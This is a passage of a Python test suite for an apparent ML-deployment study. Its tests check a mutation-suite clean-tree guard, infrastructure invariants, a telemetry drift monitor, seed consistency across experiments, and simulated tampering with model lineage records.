    # It must exit *here*, not somewhere later. With the `sys.exit(1)`
    # removed, `main()` runs on to the anchoring pass, which fails on the
    # doctored results and exits 1 of its own accord, so both assertions
    # above hold while the branch they name does nothing. A test satisfied by
    # a DIFFERENT exit pins that other exit.
    assert "NOT ANCHORED IN THE PROSE" not in out, (
        "the deriver carried on past the disagreement and exited at the "
        "anchoring pass instead, so this test is satisfied by an exit it does "
        "not name")


def test_the_sweep_refuses_a_dirty_tracked_test_file_and_not_a_dirty_readme():
    """A dirty tracked test file is refused, and a dirty README is not.

    What "caught" MEANS is decided by the tests: caught is exactly "the named
    test failed", so a modified tracked test file is the one kind of edit that
    changes it. tree_is_clean() refuses it, along with a dirty mutation TARGET
    and any untracked .py.

    The two halves are asserted together. A check that refuses everything
    dirty would be disabled by the first person it inconvenienced, which is
    the reason the README case is allowed and is asserted here so it stays
    allowed. Refusing the test file while still passing the README is the
    behavior; either half alone is satisfied by a broken implementation.

    The porcelain output is supplied and not taken from git, because the
    real tree is dirty in ways that would let a no-op patch produce the
    refusal this asserts. The single-line detail below cannot come from this
    repository's actual `git status`, so a patch that failed to take effect
    fails the test instead of passing it by accident.
    """
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "mutation_suite_dirty", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "mutation_suite.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    class _Result:
        returncode = 0

        def __init__(self, out):
            self.stdout = out

    class _FakeSubprocess:
        """Only `run`, so anything else this function starts using is loud.

        It answers by subcommand. `tree_is_clean` asks git two questions
        (`rev-parse --show-prefix`, to learn where ROOT sits inside the
        repository, and then `status --porcelain`), and a fake that
        returned the porcelain text to both would tell the function it was
        in a subdirectory named by a status line.
        """

        def __init__(self, out):
            self._out = out

        def run(self, *a, **k):
            if "rev-parse" in a[0]:
                return _Result("")        # ROOT *is* the repository root
            return _Result(self._out)

    target = sorted({m["file"] for m in mod.MUTATIONS})[0]
    # A tracked test file that is NOT itself a mutation target, so the refusal
    # cannot be credited to the target rule that already existed.
    test_file = "tests/test_registry.py"
    assert test_file not in {m["file"] for m in mod.MUTATIONS}, (
        "%s became a mutation target, so this no longer tests the new rule"
        % test_file)

    real = mod.subprocess
    try:
        mod.subprocess = _FakeSubprocess(" M %s\n" % test_file)
        clean, detail = mod.tree_is_clean()
        assert not clean, (
            "a modified tracked test file was accepted; the sweep would score "
            "'caught' against tests nobody has committed")
        assert detail.strip() == "M %s" % test_file, (
            "the refusal does not name the file it refused, detail was %r"
            % detail)

        mod.subprocess = _FakeSubprocess(" M README.md\n")
        clean, detail = mod.tree_is_clean()
        assert clean, (
            "a dirty README was refused; that makes the suite unusable during "
            "ordinary work, which is how a check gets deleted: %r" % detail)

        mod.subprocess = _FakeSubprocess(" M %s\n" % target)
        clean, _ = mod.tree_is_clean()
        assert not clean, (
            "a dirty mutation target was accepted, so the rule that was "
            "already there has been broken by the new one")

        # The Path git quotes. A path that is not plain ASCII comes back as
        # `?? "tests/test_caf\303\251.py"`, which ends in `.py"`, so the
        # untracked-Python refusal, which tests endswith(".py"), must fire on
        # the one shape a person would use to smuggle a conftest past it.
        for quoted in ('?? "tests/test_caf\\303\\251.py"',
                       '?? "tests/w\\303\\251ird/"'):
            mod.subprocess = _FakeSubprocess(quoted + "\n")
            clean, _ = mod.tree_is_clean()
            assert not clean, (
                "a quoted untracked path was accepted: %s -- an untracked "
                "file must not be able to decide what 'caught' means while "
                "this check looks away from it by construction" % quoted)
    finally:
        mod.subprocess = real


def test_every_mutation_names_a_target_that_exists_exactly_once():
    """The mutation suite is a gate whose own targets are checked.

    Each entry patches by literal string replacement. A target that no longer
    occurs makes the suite refuse to start, which is visible; a target that
    occurs twice would patch the first site only and measure something other
    than the entry describes, which is not.
    """
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "mutation_suite", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "mutation_suite.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    root = pathlib.Path(__file__).resolve().parent.parent
    assert mod.MUTATIONS, "no mutations are declared"
    for m in mod.MUTATIONS:
        body = (root / m["file"]).read_text()
        assert body.count(m["find"]) == 1, (
            "%s: target string occurs %d times in %s, not once"
            % (m.get("name", m["find"][:40]), body.count(m["find"]), m["file"]))
        assert m["replace"] != m["find"], (
            "%s: the replacement is the original, so the mutation is a no-op"
            % m.get("name", m["find"][:40]))


def test_every_infrastructure_invariant_is_shown_to_fail():
    """The infra checker, and proof that no predicate is vacuous.

    A test that chooses the breaking edits itself measures the imagination of
    whoever wrote it, and certifies as non-vacuous any predicate blind to a
    dimension it did not think to try. So the falsifiers live beside the
    predicates and the checker's own harness applies them.

    This asserts the harness reports nothing, that every invariant declares
    at least one falsifier, and that two specific edits are among the
    declared ones: a condition operator inverted from deny to allow, and a
    seccomp profile set to Unconfined. Both are edits a presence check reads
    as safe, and naming them here keeps either from being dropped.
    """
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "check_infra", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "check_infra_claims.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    assert mod.INVARIANTS, "no invariants are declared"
    for name, where, promise, holds, falsifiers in mod.INVARIANTS:
        assert mod._flat(promise) in mod._flat(mod._text(where)), (
            "%s: the promise is not in %s any more" % (name, where))
        assert holds(), "%s: does not hold on this tree" % name
        assert falsifiers, "%s: declares no falsifier" % name

    assert mod.falsify() == [], (
        "a predicate cannot be shown to fail: %s" % mod.falsify())

    declared = {(rel, before) for _, _, _, _, fs in mod.INVARIANTS
                for rel, before, _ in fs}
    for rel, before in [
            ("terraform/modules/identity/main.tf",
             'test     = "ForAllValues:StringNotEquals"'),
            ("k8s/mlflow.yaml", "type: RuntimeDefault")]:
        assert (rel, before) in declared, (
            "%s in %s escaped this checker once and is no longer among the "
            "declared falsifiers" % (before, rel))


# --- the statistic the monitor is allowed to see ------------------------
def test_the_telemetry_separates_what_a_fleet_knows_from_what_it_cannot():
    """Two rates per window, and only one of them exists on a real fleet.

    `person_rate` divides by objects looked at, which the fleet counts for
    itself. `person_rate_oracle` divides by the people who were really there,
    which is a label. The state with content is a window where the two differ,
    because a telemetry row where they agree cannot show which was published.

    The oracle row is pinned to its numerator and not to its own formula.
    Asserting the field equals the expression that produced it passes whatever
    that expression is. The weights here misclassify deliberately, giving 60
    person predictions against 41 people who were really there, so a numerator
    of predictions yields 1.46, and a recall above 1.0 is not a thing. The
    assertions below fail on that numerator and pass on hits over people.
    """
    reg = _reg("v1")
    fleet = Fleet(4, poll_every=120)
    for _ in range(WINDOW * 4):
        fleet.tick(reg, lambda v: [[0.5, 0.5, 0.0, 0.0, 0.0],
                                   [0.0, 0.5, 0.5, 0.0, 0.0],
                                   [0.0, 0.0, 0.5, 0.5, 0.0]])
    w = fleet.telemetry[0]
    assert w["person_rate"] == w["persons_found"] / w["objects"]
    assert w["person_rate"] != w["person_rate_oracle"], (
        "the two statistics agree here, so this window cannot tell them apart")

    assert w["persons_hit"] < w["persons_found"], (
        "no person false positive in this window, so hits and finds are "
        "equal here and this test would pass on either numerator")
    assert w["person_rate_oracle"] < w["persons_found"] / w["persons_true"], (
        "the oracle rate is counting finds rather than hits, which is "
        "(TP + FP) / P and is not recall")
    assert w["person_rate_oracle"] == w["persons_hit"] / w["persons_true"]


def test_the_monitor_watches_the_deployable_field_and_not_the_oracle():
    """A monitor that reached for the labels would be undeployable.

    Handed windows where the deployable rate collapses and the oracle rate
    does not, the default monitor has to alert. Handed the mirror image, it
    must not alert. One field is read and the other is not.
    """
    steady = [{"person_rate": 0.90, "person_rate_oracle": 0.90}
              for _ in range(10)]
    m = RateMonitor(k_sigma=2.0)
    m.fit(steady + [{"person_rate": 0.92, "person_rate_oracle": 0.88}])
    collapse = {"person_rate": 0.0, "person_rate_oracle": 0.95}
    assert m.observe(collapse) is False, "one dip is not an alert"
    assert m.observe(collapse) is True, "the deployable field was not read"

    m2mon = RateMonitor(k_sigma=2.0)
    m2mon.fit(steady + [{"person_rate": 0.92, "person_rate_oracle": 0.88}])
    oracle_only = {"person_rate": 0.95, "person_rate_oracle": 0.0}
    assert m2mon.observe(oracle_only) is False
    assert m2mon.observe(oracle_only) is False, (
        "the monitor alerted on a field a real fleet cannot compute")


def test_m2_the_oracle_sweep_asks_for_the_oracle_field(monkeypatch):
    """The comparison is only a comparison if the second sweep changes field.

    Watched by capturing what the sweep is asked for, because a sweep that
    silently re-ran the deployable statistic would publish two identical
    rates and call the difference between them the value of the labels.
    """
    seen = []

    def fake_sweep(good_w, cache, k_sigma, field):
        seen.append(field)
        return []

    monkeypatch.setattr(m2, "_sweep", fake_sweep)
    m2.oracle_sweep()
    assert seen == ["person_rate_oracle"]


def test_m2_the_two_columns_are_run_at_the_same_fleet_seeds(monkeypatch):
    """The sentence under M2's table is a claim about seeds.

    "Both come from the same trials at the same seeds, so the difference
    between them is the value of the labels and nothing else." That sentence
    is what makes "the oracle catches 2.1 points more" mean anything: two
    columns drawn at different seeds differ by the draw as well, and the gap
    stops being the price of the labels.

    The seeds come from one expression, `900 + 1000 * t`, which `run` and
    `_sweep` both use. Two columns drawn from separate copies of it drift
    apart when one copy changes (`1900 + 1000 * t`), and nothing else compares
    them: `run_all.py --check` would report the results moving, but once
    somebody regenerated, the README figure would be re-derived from the new
    numbers and every gate would be green with the sentence false.

    Watched at the call, not by reading the source: the seeds each sweep
    actually asks for are recorded and compared. A fix that made the two
    expressions merely LOOK alike would not pass this.
    """
    asked = {"deployable": [], "oracle": []}
    real_trial = m2._trial

    def fake_trial(good_w, cand_w, n_robots, fleet_seed, k_sigma,
                   poll_every=120, field="person_rate", person_drift=0.0):
        key = "oracle" if field == "person_rate_oracle" else "deployable"
        asked[key].append((n_robots, fleet_seed))
        return None

    monkeypatch.setattr(m2, "_trial", fake_trial)
    monkeypatch.setattr(m2, "FRACTIONS", (0.0, 0.10))
    monkeypatch.setattr(m2, "FLEETS", (2, 4))
    monkeypatch.setattr(m2, "TRIALS", 3)
    monkeypatch.setattr(m2, "build",
                        lambda *a, **k: ({"w": 1}, None, {"person_recall": 1.0,
                                                          "accuracy": 1.0},
                                         None))
    monkeypatch.setattr(m2, "artifact_sha", lambda w: "sha")
    monkeypatch.setattr(m2, "reseed_check", lambda k_sigma=3.0: [])
    # The sensitivity sweep, for the same reason as reseed_check. This
    # test compares the trials the two GRID columns ask for. Any other caller
    # of `_trial` inside `run()` lands in the same recorder and is counted as
    # a grid trial, so a new caller of `_trial` has to say whether it belongs
    # in this comparison.
    monkeypatch.setattr(m2, "sensitivity_sweep", lambda ks=None: [])
    # The same holds for `drift_check`. It runs the null column at a
    # drifting person rate, so its trials are not the grid's and would show
    # up here as an oracle column that asked for seeds the deployable one
    # never did.
    monkeypatch.setattr(m2, "drift_check",
                        lambda k_sigma=3.0, drifts=None: [])
    m2.run()

    assert asked["deployable"], "the deployable sweep asked for no trial"
    assert asked["oracle"], "the oracle sweep asked for no trial"
    assert asked["deployable"] == asked["oracle"], (
        "the two columns are not run at the same (fleet size, seed) pairs, so "
        "their difference is not the value of the labels:\n  deployable %r\n"
        "  oracle     %r" % (asked["deployable"][:6], asked["oracle"][:6]))


def test_the_oracle_monitor_reads_the_oracle_field_when_asked():
    """A monitor handed the oracle field has to actually watch it."""
    m = RateMonitor(k_sigma=2.0, field="person_rate_oracle")
    m.fit([{"person_rate": 0.90, "person_rate_oracle": 0.90}
           for _ in range(10)]
          + [{"person_rate": 0.88, "person_rate_oracle": 0.92}])
    dip = {"person_rate": 0.95, "person_rate_oracle": 0.0}
    assert m.observe(dip) is False
    assert m.observe(dip) is True


# --- M2. two rates, two subsets -----------------------------------------
def test_m2_each_rate_is_taken_over_the_subset_it_is_a_rate_of():
    """The subsets differ in both alerts and trials, so a swap moves both.

    Equal-sized subsets would make a rate over the wrong one, or over all the
    rows pooled, land on a number that could be right by coincidence.
    """
    rows = [{"is_real_regression": True, "alerts": 8, "trials": 10},
            {"is_real_regression": True, "alerts": 7, "trials": 10},
            {"is_real_regression": False, "alerts": 1, "trials": 40}]
    two = m2.rates(rows)
    assert two["catch_rate_overall"] == 0.75
    assert two["false_alarm_rate_overall"] == 0.025
    pooled = round(16 / 60, 4)
    assert pooled not in two.values()


def test_m2_an_empty_subset_reports_zero_rather_than_dividing_by_it():
    assert m2.rates([{"is_real_regression": True, "alerts": 1, "trials": 2}]
                    )["false_alarm_rate_overall"] == 0.0


def test_m2_the_null_deploy_is_the_same_model_under_a_new_version(monkeypatch):
    """The false alarm column means nothing if the null deploy regressed.

    Any alert on a deploy that changed no weights is spurious by construction,
    which is the claim the column rests on. Measured on a run reduced to one
    fleet size and two trials, because the claim is about which model the row
    used and not about how many times it was tried.
    """
    monkeypatch.setattr(m2, "FRACTIONS", (0.0, 0.40))
    monkeypatch.setattr(m2, "FLEETS", (8,))
    monkeypatch.setattr(m2, "TRIALS", 2)
    out = m2.run()
    null = [r for r in out["rows"] if r["corrupt_fraction"] == 0.0]
    real = [r for r in out["rows"] if r["corrupt_fraction"] == 0.40]
    assert null and real
    assert all(r["is_real_regression"] is False for r in null)
    assert all(r["person_recall_drop"] == 0.0 for r in null)
    assert all(r["accuracy_drop"] == 0.0 for r in null)
    assert all(r["person_recall_drop"] > 0.0 for r in real)
    assert out["catch_rate_overall"] > out["false_alarm_rate_overall"]


def test_m2_the_reseeds_are_seeds_the_published_run_did_not_use():
    """A reseed that reuses the original seed measures the same thing again.

    The published run walks 900 + 1000 * trial, so any base in that range
    would re-run trials the headline already counted.
    """
    assert len(set(m2.RESEEDS)) == len(m2.RESEEDS) >= 3
    # Derived from the code, not re-implemented beside it. A copy of the
    # formula `900 + 1000 * i` in the test would compare the reseeds against
    # seeds the published run no longer used once `_fleet_seed` changed, and
    # keep passing. Asking `_fleet_seed` keeps the comparison against the
    # seeds the headline really draws.
    published = {m2._fleet_seed(i) for i in range(m2.TRIALS)}
    spans = {}
    for base in m2.RESEEDS:
        used = {m2._fleet_seed(i, base) for i in range(m2.TRIALS)}
        assert not (used & published), base
        spans[base] = used
    # Against each other. Distinct bases do not mean distinct seeds: if the
    # bases are closer together than each span is wide, consecutive pairs
    # share seeds, and a shared seed is a bit-identical trial, since a trial
    # is a pure function of (weights, n_robots, fleet_seed, k_sigma). Reseeds
    # that re-run each other's trials answer a narrower question than the one
    # the README asks them.
    for a, b in itertools.combinations(sorted(spans), 2):
        shared = spans[a] & spans[b]
        assert not shared, (
            "reseeds %d and %d share %d fleet seeds (%s); they are %d apart "
            "and each span is %d wide, so they are not independent draws"
            % (a, b, len(shared), sorted(shared)[:3], b - a,
               m2.SEED_STRIDE * (m2.TRIALS - 1)))


def test_m2_the_reseeds_watch_the_same_regression_the_light_table_publishes():
    """README says the reseed rows are "at the same light regression".

    The reseed rows carry no fraction of their own, so neither the suite nor
    the deriver sees the fraction `reseed_check` asks `build` for. It has to
    equal `FRACTIONS[2]`, which the README's light table is drawn from.
    Watched at the call, like the seeds: what `reseed_check` asks `build` for
    is recorded and compared against the constant the table uses.
    """
    asked = []
    monkeypatch_target = m2.build

    def fake_build(frac=0.0, *a, **k):
        asked.append(frac)
        return ({"w": 1}, None, {"person_recall": 1.0, "accuracy": 1.0}, None)

    m2.build = fake_build
    real_trial = m2._trial
    m2._trial = lambda *a, **k: None
    try:
        m2.reseed_check()
    finally:
        m2.build = monkeypatch_target
        m2._trial = real_trial

    assert m2.LIGHT_FRACTION in asked, (
        "reseed_check never asked for the light regression the README table "
        "publishes (%r); it asked for %r" % (m2.LIGHT_FRACTION, asked))
    assert m2.LIGHT_FRACTION == m2.FRACTIONS[2], (
        "the light fraction stopped being the cell the grid publishes")


def test_m2_the_monotone_flag_can_see_a_column_that_is_not_monotone():
    """The flag is a claim about the ordering, so it has to fail on a break.

    Handed a rising column and a column with one cell pushed down, because a
    flag that reads True on both is the ordering claim asserting itself.
    """
    rising = {"2": 4, "4": 9, "8": 12, "16": 12}
    assert m2.climbs_with_fleet(rising) is True
    assert m2.climbs_with_fleet(dict(rising, **{"8": 1})) is False
    assert m2.climbs_with_fleet(dict(rising, **{"16": 0})) is False
    flat = {str(n): 7 for n in (2, 4, 8, 16)}
    assert m2.climbs_with_fleet(flat) is True, "non-decreasing, not increasing"


def test_m2_a_trial_that_never_alerts_returns_none_and_not_a_latency():
    """A trial counted as an alert at the watch limit is a silent catch rate.

    Two states, either side of a threshold nothing can cross: a monitor asked
    for a fifty-sigma drop never fires, and one asked for no drop at all fires
    at once.
    """
    good_w, _, _, _ = common.build()
    bad_w, _, _, _ = common.build(0.40)
    assert m2._trial(good_w, good_w, 4, 900, k_sigma=50.0) is None, (
        "a fifty-sigma drop cannot happen, so nothing should be reported")
    fired = m2._trial(good_w, bad_w, 4, 900, k_sigma=3.0)
    assert isinstance(fired, int) and fired > 0


# --- M3. the denominator is the first result ----------------------------
def test_m3_the_denominator_is_the_set_the_sweep_actually_walked(m3_result):
    """A denominator scoped to the gate's list reads as the record's total.

    The published string is "8 of 8", and the eight has to be the number of
    fields the sweep tampered with. A sweep over five reporting "5 of 5" is
    also true and says something else.
    """
    n = len(lineage.COVERED)
    assert n == 8
    assert len(m3_result["tamper"]) == len(m3.ATTACKERS) * n
    for key in ("tamper_caught_when_sha_not_recomputed",
                "tamper_caught_when_sha_recomputed",
                "tamper_caught_when_every_hash_recomputed"):
        assert m3_result["summary"][key].endswith("of %d" % n)
    walked = {r["link"] for r in m3_result["tamper"]}
    assert walked == set(lineage.COVERED)


def test_m3_every_attacker_is_swept_over_every_link(m3_result):
    """Three attackers, and a row missing one is a count of a case never run.

    The three are named here instead of read from the module. A test that
    loops over the same constant the sweep loops over agrees with it however
    short it gets, which is the denominator fault one level up.
    """
    n = len(lineage.COVERED)
    assert m3.ATTACKERS == ("careless", "recompute", "thorough")
    for attacker in ("careless", "recompute", "thorough"):
        rows = [r for r in m3_result["tamper"] if r["attacker"] == attacker]
        assert len(rows) == n, attacker
        assert {r["link"] for r in rows} == set(lineage.COVERED), attacker


def test_m3_each_attacker_defeats_more_than_the_one_before(m3_result):
    """The result is the gap between the three rows, so all three must move.

    Two rows carrying the same count would mean the stronger attacker bought
    nothing, and the interesting half of M3 had silently stopped happening.
    """
    counts = [int(m3_result["summary"][k].split()[0]) for k in (
        "tamper_caught_when_sha_not_recomputed",
        "tamper_caught_when_sha_recomputed",
        "tamper_caught_when_every_hash_recomputed")]
    assert counts[0] > counts[1] > counts[2]
    assert counts[0] == len(lineage.COVERED)


def test_m3_a_thorough_attacker_gets_the_training_config_past_the_record():
    """The claim the redundant pair is there to support.

    Both hashes are unkeyed sha256 over values the editor already holds, so
    recomputing the second costs a line. Asked directly rather than through
    the sweep, because this is the sentence the README rests on.
    """
    rec = lineage.make(dataset_manifest="d" * 64, code_sha="c" * 64,
                       config={"epochs": 400}, container_digest="x" * 64,
                       artifact_sha="a" * 64, metrics={})
    careless = m3._tamper(rec, "config", "careless")
    thorough = m3._tamper(rec, "config", "thorough")
    assert lineage.self_check(careless)[0] is False
    assert lineage.self_check(thorough)[0] is True
    assert thorough["config"] != rec["config"], "the edit has to survive"


def test_m3_the_one_edit_a_thorough_attacker_cannot_hide_is_a_pointless_one(
        m3_result):
    """Named, because "1 of 8" invites the question which one.

    Recomputing every derived hash hides an edit to any field that carries
    meaning. The exception is an edit to the redundant hash itself, which
    changes nothing an attacker wants changed.
    """
    survived = {r["link"] for r in m3_result["tamper"]
                if r["attacker"] == "thorough" and r["detected_by_self_check"]}
    assert survived == {"config_sha"}


def test_m3_the_survivors_of_a_recomputed_hash_are_the_redundant_pair(
        m3_result):
    """The pair costs the middle attacker one extra step, and no more.

    A single hash over everything falls to one recompute. `config` and
    `config_sha` survive that because the record stores a value and a hash of
    that value separately, and the pair is a second check.
    """
    survived = {r["link"] for r in m3_result["tamper"]
                if r["attacker"] == "recompute" and r["detected_by_self_check"]}
    assert survived == {"config", "config_sha"}


def test_m3_tampering_with_an_object_field_keeps_it_an_object():
    """Otherwise the break is caught as a type change and not as a value one."""
    rec = {"config": {"learning_rate": 0.5}, "code_sha": "a" * 64}
    assert isinstance(m3._tamper(rec, "config", "careless")["config"], dict)
    assert m3._tamper(rec, "config", "careless")["config"] != rec["config"]
    assert m3._tamper(rec, "code_sha", "careless")["code_sha"] != rec["code_sha"]


def test_m3_a_link_that_did_not_move_is_never_reported_as_drift(m3_result):
    """The negative control, and the only thing that forces a comparison.

    Every run moves one link and checks all three. Without the two that did
    not move, `detected` need never compare anything: a check answering "this
    link was retained" produces the identical table to one answering "this
    link was retained and disagrees".
    """
    quiet = [r for r in m3_result["drift"]
             if r["link_checked"] != r["link_that_moved"]]
    assert quiet, "nothing was checked except the link that moved"
    assert all(not r["detected"] for r in quiet)
    retained_and_quiet = [r for r in quiet
                          if r["link_checked"] in r["retained"]]
    assert retained_and_quiet, (
        "every quiet row was unretained, so none of them had to compare")
    assert m3_result["summary"]["drift_false_alarms"].startswith("0 of ")


def test_m3_drift_is_blind_exactly_where_the_link_was_not_retained(m3_result):
    """Undetected and unretained are different answers and read the same.

    The word in the name is "exactly", so both halves are asserted. The blind
    rows have to be blind, and every break on a link that WAS retained has to
    be caught. Asserting only the blind half leaves the published "2 of 3"
    free to become "0 of 3" with nothing red.
    """
    breaks = [r for r in m3_result["drift"]
              if r["link_checked"] == r["link_that_moved"]]
    partial = [r for r in breaks if len(r["retained"]) == 2]
    blind = [r for r in partial if r["undetectable_because_not_retained"]]
    assert blind, "partial retention that sees everything is not partial"
    assert all(r["link_that_moved"] == "dataset" for r in blind)
    assert all(not r["detected"] for r in blind)
    watched = [r for r in breaks
               if not r["undetectable_because_not_retained"]]
    assert len(watched) == 5, len(watched)
    assert all(r["detected"] for r in watched), (
        "a break on a link the platform still holds went unreported")
    full = [r for r in breaks if len(r["retained"]) == 3]
    assert all(r["detected"] for r in full)


def test_m3_an_attacker_holding_the_record_and_the_world_is_not_caught(
        m3_result):
    """The two halves of M3 are one line seen from two ends.

    Both checks pass and neither is wrong: the record describes what is
    there, and what is there was chosen by the attacker. Published because
    leaving it out is what makes drift read as a second line of defense.
    """
    combined = m3_result["record_and_world"]
    assert combined["config_edit_survived"] is True, (
        "nothing was actually changed, so passing means nothing")
    assert combined["self_check_detected"] is False
    assert set(combined["drift_detected_per_link"]) == {
        "dataset_manifest", "code_sha", "artifact_sha"}
    assert not any(combined["drift_detected_per_link"].values())
    assert m3_result["summary"]["record_and_world_attacker_caught"] == "0 of 4"


# --- M4. three rebuild paths that are easy to collapse into two ----------
def test_m4_the_retained_row_is_not_the_recipe_row_under_another_name(
        monkeypatch):
    """The one state where retention and regeneration disagree.

    The two paths agree whenever the generator is deterministic and the
    recipe is right, which is every ordinary run, so a retained row that
    silently regenerates from the seed reports a pass for the wrong
    reason. Moving the corruption seed out from under the recipe separates
    them: retention still holds the original rows and the recipe now
    rebuilds something else.
    """
    monkeypatch.setattr(m4, "CORRUPT_SEED", m4.CORRUPT_SEED + 1)
    row = m4.measure(0.40)
    assert row["dataset_retained"]["bit_identical"] is True
    assert row["recipe_recorded"]["bit_identical"] is False


def test_the_experiments_take_the_training_and_corruption_seeds_from_common():
    """No experiment re-types the seed that builds or corrupts the dataset.

    `common.TRAIN_SEED` and `common.TEST_SEED` pick the training and test
    rows and `common.CORRUPT_SEED` picks which labels are flipped. A literal
    copy of any of them in an experiment, or a module-level name of the same
    spelling, agrees until one of them moves, and then compares against a
    dataset nothing trained on.
    """
    import ast
    from experiments import common
    root = pathlib.Path(__file__).resolve().parent.parent
    seeds = {"TRAIN_SEED", "TEST_SEED", "CORRUPT_SEED"}
    copies = []
    for path in sorted((root / "experiments").glob("*.py")):
        tree = ast.parse(path.read_text())
        if path.name != "common.py":
            for node in ast.walk(tree):
                targets = (node.targets if isinstance(node, ast.Assign)
                           else [node.target]
                           if isinstance(node, (ast.AnnAssign, ast.AugAssign))
                           else [])
                for t in targets:
                    for n in ast.walk(t):
                        if isinstance(n, ast.Name) and n.id in seeds:
                            copies.append("%s:%d assigns %s"
                                          % (path.name, node.lineno, n.id))
        for node in ast.walk(tree):
            if not (isinstance(node, ast.Call)
                    and isinstance(node.func, ast.Attribute)):
                continue
            literal = [a.value for a in
                       list(node.args) + [k.value for k in node.keywords]
                       if isinstance(a, ast.Constant)
                       and isinstance(a.value, int)]
            for seed in (common.TRAIN_SEED, common.TEST_SEED):
                if node.func.attr == "dataset" and seed in literal:
                    copies.append("%s:%d dataset(%d)"
                                  % (path.name, node.lineno, seed))
            if node.func.attr == "corrupt_person_labels" and literal:
                copies.append("%s:%d corrupt_person_labels(.., %r, ..)"
                              % (path.name, node.lineno, literal))
    assert not copies, copies
    assert m4._recipe(0.40)["corrupt_seed"] == common.CORRUPT_SEED


def _m4_rows(**falsify):
    """Two rows, clean and corrupted, with named sub-fields set False."""
    rows = []
    for frac in (0.0, 0.40):
        rows.append({
            "corrupt_fraction": frac,
            "dataset_retained": {"bit_identical": True},
            "recipe_recorded": {"bit_identical": True},
            "manifest_only": {"bit_identical": True,
                              "manifest_mismatch_detected": True}})
    for key, path in falsify.items():
        outer, inner = path
        rows[-1][outer][inner] = False
    return rows


@pytest.mark.parametrize("field,path", [
    ("bit_identical_with_dataset_retained",
     ("dataset_retained", "bit_identical")),
    ("bit_identical_from_recipe", ("recipe_recorded", "bit_identical")),
    ("bit_identical_from_manifest_only", ("manifest_only", "bit_identical")),
    ("manifest_mismatch_always_detected",
     ("manifest_only", "manifest_mismatch_detected")),
])
def test_m4_each_summary_field_answers_for_its_own_rows(field, path):
    """One field falsified at a time, so no column can be a literal.

    A fixture whose rows are all True lets `all`, `any` and a typed True
    agree, and three of the four columns in the published summary are all
    True on the real run. Falsifying exactly one sub-field has to move
    exactly one column, which also catches a column reading the wrong row.
    """
    # The verdict fields are booleans; the population field is a count.
    # `manifest_mismatch_rows` exists so an `all` over one row cannot read
    # as a sweep, and it is an int, so the sweep below has to say which
    # fields it is talking about and cannot assert that every value is True.
    verdicts = {k: v for k, v in m4.summarize(_m4_rows()).items()
                if not k.endswith("_rows")}
    assert verdicts and all(v is True for v in verdicts.values()), (
        "the untouched fixture must read all True, or the test proves little")
    summary = m4.summarize(_m4_rows(bad=path))
    assert summary[field] is False
    for other, value in summary.items():
        if other == field or other.endswith("_rows"):
            continue
        assert value is True, "%s moved when %s was falsified" % (other, field)
    # The population is reported and is not zero. An `all` over nothing
    # reads True having checked nothing, which is what this field exists to
    # make visible.
    assert summary["manifest_mismatch_rows"] >= 1


def test_m4_the_mismatch_column_asks_only_the_rows_that_had_a_mismatch():
    """A clean rebuild has nothing to mismatch, and answering for it is wrong.

    The manifest of an uncorrupted rebuild equals the recorded one, so its
    `manifest_mismatch_detected` is False for the right reason. Folding that
    row into the summary turns "always detected" into False and refutes P2 on
    the strength of a row where there was nothing to detect.
    """
    rows = _m4_rows()
    rows[0]["manifest_only"]["manifest_mismatch_detected"] = False
    rows[1]["manifest_only"]["manifest_mismatch_detected"] = True
    assert m4.summarize(rows)["manifest_mismatch_always_detected"] is True
    rows[1]["manifest_only"]["manifest_mismatch_detected"] = False
    assert m4.summarize(rows)["manifest_mismatch_always_detected"] is False, (
        "the corrupted row is the one it has to read")
    # With no corrupted row at all the answer is None, NOT True. `all()`
    # over an empty population reads True having examined nothing, and a
    # verdict that cannot tell "every one passed" from "there were none" is
    # the vacuous sweep this suite refuses everywhere else.
    clean_only = [r for r in _m4_rows() if not r["corrupt_fraction"]]
    assert clean_only, "the fixture has no clean row to build this case from"
    empty = m4.summarize(clean_only)
    assert empty["manifest_mismatch_always_detected"] is None
    assert empty["manifest_mismatch_rows"] == 0


def test_m4_the_summary_is_an_all_and_not_an_any():
    """The rows disagree, which is the only state that tells them apart.

    Manifest-only rebuilds bit-identically on the clean model and not on the
    corrupted one, so a summary built with `any` reads True and a summary
    built with `all` reads False, and only one of them is the claim.
    """
    rows = _m4_rows()
    rows[0]["manifest_only"]["bit_identical"] = True
    rows[1]["manifest_only"]["bit_identical"] = False
    summary = m4.summarize(rows)
    assert summary["bit_identical_from_manifest_only"] is False
    assert any(r["manifest_only"]["bit_identical"] for r in rows), (
        "one row must still be True, or `any` and `all` agree here")


def test_m4_the_recall_delta_is_the_rebuild_minus_the_original():
    """The README says HIGHER, so the sign is the claim.

    Read off a row where the two recalls differ, because a delta computed the
    other way round is the same number on a row where they agree.
    """
    row = m4.measure(0.40)["manifest_only"]
    assert row["person_recall_of_rebuild"] != row["person_recall_of_original"]
    assert row["person_recall_delta"] == round(
        row["person_recall_of_rebuild"] - row["person_recall_of_original"], 6)
    assert row["person_recall_delta"] > 0


# --- M5. the table is the measurement -----------------------------------
def test_m5_every_published_column_is_measured_and_four_of_five_vary(
        m5_result):
    """A column typed as a literal is constant, and constant reads as measured.

    Four of the five published columns have to disagree with themselves
    somewhere in the table, or nothing in them could have moved when the code
    did. The fifth, truncation, is uniformly false and that IS its result, so
    it is asserted uniform here and shown to be measured by the unit test that
    hands it an unchained log.

    Every column the table prints is named, because a column added to the
    README without being added here is a column nothing checks.
    """
    printed = ("reaches_fleet", "gate_enforced", "audit_recorded",
               "tamper_evident", "truncation_evident")
    for column in printed:
        assert all(column in p for p in m5_result["paths"]), column
    for column in printed[:4]:
        values = {p[column] for p in m5_result["paths"]}
        assert values == {True, False}, column
    assert {p["truncation_evident"] for p in m5_result["paths"]} == {False}


def test_m5_the_summary_counts_only_the_paths_that_reach_the_fleet(m5_result):
    """The headline sentence is a count over a subset, not over the table.

    Two paths are gated and do not reach the fleet, so the count over the
    reaching paths and the count over all of them are different numbers here.
    A summary taken over the whole table would read three gated instead of
